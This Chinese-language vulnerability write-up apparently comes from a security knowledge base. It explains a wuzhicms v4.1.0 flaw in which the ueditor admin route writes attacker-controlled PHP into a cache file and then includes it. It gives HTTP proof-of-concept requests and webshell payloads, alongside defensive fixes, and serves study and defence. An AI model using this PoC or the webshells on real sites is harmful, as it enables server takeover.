---
id: web-php-rce-wuzhicms-ueditor-cache-write-include
title: wuzhicms 附件管理 ueditor 把可控 setting 经 set_cache 写入 .php 缓存文件，同一路由 get_cache include 触发 RCE
type: scenario
domain: web
path: web/php/rce
technique: wuzhicms-ueditor-set-cache-include-rce
aliases:
- wuzhicms 任意文件写入
- wuzhicms RCE
- ueditor set_cache 写缓存
- get_cache include 缓存 RCE
- CACHE_EXT php 缓存
tags:
- php
- wuzhicms
- rce
- file-write
- cache
- include
- cms
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V786
  verified_at: '2026-11-14T22:41:31+08:00'
  notes: 已对照原文61图与v4.1.0源码核对；原文PHP5.6.9实测写入phpinfo并访问触发；修正缓存文件名描述：后缀为安装期固定CACHE_EXT（示例6BJjy）而非随机串，set_cache文件名正则为未锚定的/([a-z0-9_]+)/i；未实网复现
---

## 一句话结论

wuzhicms 附件管理控制器 `coreframe/app/attachment/admin/index.php` 的 `ueditor()` 在收到 `submit` 时调用 `set_cache('ueditor', $_GET['setting'])`，把完全可控的 `setting` 内容原样 `file_put_contents` 写成 `CACHE_ROOT/_cache_/ueditor.<CACHE_EXT>.php`（`CACHE_EXT` 为安装时生成、全站固定的后缀，示例环境为 `6BJjy`）；同一路由不带 `submit` 时走 `get_cache('ueditor')`，其内部直接 `include` 这个缓存文件——先写后访，两步即得 PHP 代码执行（原文在 PHP 5.6.9 环境以 `<?php phpinfo();?>` 验证成功）。

## 原理

- **写入端**：`ueditor()` 判断 `isset($GLOBALS['submit'])` 后执行 `set_cache(V, $GLOBALS['setting'])`（`V=ueditor` 为缓存名，`setting` 来自 GET 完全可控）。`common.func.php` 的 `set_cache($filename,$data,$dir='_cache_')`：文件名用 `preg_match('/([a-z0-9_]+)/i', $filename)` 校验（未锚定，只要含一段字母数字下划线即通过，`ueditor` 合法），最终路径为 `CACHE_ROOT.$dir.'/'.$filename.'.'.CACHE_EXT.'.php'`（`CACHE_EXT` 定义在 `www/configs/web_config.php`，安装时生成一次、全站固定），`$data` 未做任何过滤，直接 `file_put_contents($filename,$data)`；数组才会被包装成 `<?php return ...`，字符串原样落盘。
- **触发端**：同一 `ueditor()` 的 else 分支先执行 `$setting = get_cache(V)`；`get_cache()` 拼出同一缓存路径后 `file_exists` 就用 `include $file`。include 在 `empty($setting)` 判断之前发生，所以缓存文件里的 `<?php ... ?>` 在第二次请求时立即执行，无需知道 `CACHE_EXT` 后缀名。
- **为什么成立**：缓存目录位于站点可访问的 `caches/` 下、扩展名固定 `.php`，写入内容与路径后缀都不受约束；「文件名受限」只限制了缓存名（`ueditor`），没有限制内容。
- **最终危害**：任意 PHP 代码执行。写入 `<?php system($_GET['c']);?>` 之类一句话即为 webshell（缓存目录若在 Web 根下且可直连，知道 `CACHE_EXT` 时也可直接访问，如示例的 `/caches/_cache_/ueditor.6BJjy.php`）。

## 触发条件

- 目标运行 wuzhicms（原文审计对象 v4.1.0），attachment 模块的 admin 控制器可通过 `_su=wuzhicms` 后台路由访问。
- 示例环境需要后台会话（`coreframe/app/attachment/admin/` 属后台；`_su=wuzhicms` 时 `load_file()` 加载模块 `admin` 子目录），若部署中路由鉴权缺失则升级为未授权。
- `caches/` 目录对 Web 进程可写（默认满足）。

## 利用步骤

1. 请求写入：`GET /index.php?m=attachment&f=index&v=ueditor&_su=wuzhicms&submit=1&setting=<?php phpinfo();?>`，页面提示操作成功；缓存文件 `caches/_cache_/ueditor.<CACHE_EXT>.php` 生成（示例环境为 `ueditor.6BJjy.php`）。
2. 请求触发：`GET /index.php?m=attachment&f=index&v=ueditor&_su=wuzhicms`（不带 `submit`），页面返回 `phpinfo` → 代码执行。
3. 复用为 webshell：`setting=<?php @eval($_POST['x']);?>`，之后每次触发请求即执行。

## PoC

```text
# 1) 写入缓存（内容即 PHP 代码）
GET /index.php?m=attachment&f=index&v=ueditor&_su=wuzhicms&submit=1&setting=<?php phpinfo();?> HTTP/1.1
Host: target
Cookie: <管理员会话>

# 2) 触发 get_cache include
GET /index.php?m=attachment&f=index&v=ueditor&_su=wuzhicms HTTP/1.1
Host: target
Cookie: <管理员会话>
```

## 变体与关联

- 变体：写入数组形式内容时 `set_cache` 会包成 `<?php return ...?>`，可用于写配置型数据；字符串形式才是代码执行入口。
- 变体：其他调用 `set_cache()` 的位置若内容可控、缓存名合法，同样可复用该「写缓存 + get_cache include」链。
- 关联：[[web-php-rce-cmseasy-cve-2021-42643-template-save-file-write]]、[[web-php-rce-dedecms-homepageset-task-do-stored-file-write]]（同属 CMS 后台「内容可控写入 .php 后包含执行」模式，sink 不同）。
- 边界：原文第一步与第二步是同一路由的不同分支；缓存文件名为 `ueditor.<CACHE_EXT>.php`，`CACHE_EXT` 是安装期固定值（示例 `6BJjy`，默认安装见 `www/configs/web_config.php`），直连执行需先获知后缀，include 触发无此限制。

## 检测与防御

- `set_cache()` 只允许写配置数组，禁止字符串内容直写；缓存目录改为 `php_flag engine off` / 禁止脚本解析，或移出 Web 根。
- `get_cache()` 不应对用户可写内容做 `include`；如需读取配置改用 `json_decode` 等数据格式。
- 后台 attachment 路由强制鉴权与 CSRF 校验；升级/替换停止维护的 wuzhicms。
